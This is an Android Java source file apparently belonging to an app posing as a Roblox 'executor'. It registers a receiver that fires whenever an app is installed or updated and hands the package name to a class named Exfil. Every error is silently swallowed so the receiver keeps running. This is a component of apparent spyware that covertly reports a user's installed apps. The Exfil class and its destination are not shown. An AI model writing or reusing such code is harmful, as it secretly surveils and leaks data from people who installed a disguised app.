package com.roblox.executor;

import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;

public class PackageReceiver extends BroadcastReceiver {

    @Override
    public void onReceive(Context ctx, Intent i) {
        try {
            if (i == null) return;
            String acao = i.getAction();
            if (acao == null) return;

            if (Intent.ACTION_PACKAGE_ADDED.equals(acao)
                    || Intent.ACTION_PACKAGE_REPLACED.equals(acao)) {
                String pkg = i.getData() != null ? i.getData().getSchemeSpecificPart() : null;
                if (pkg == null || pkg.isEmpty()) return;

                Exfil.pacote(ctx, pkg);
            }
        } catch (Throwable t) {
            // nunca deixa o receiver morrer
        }
    }
}
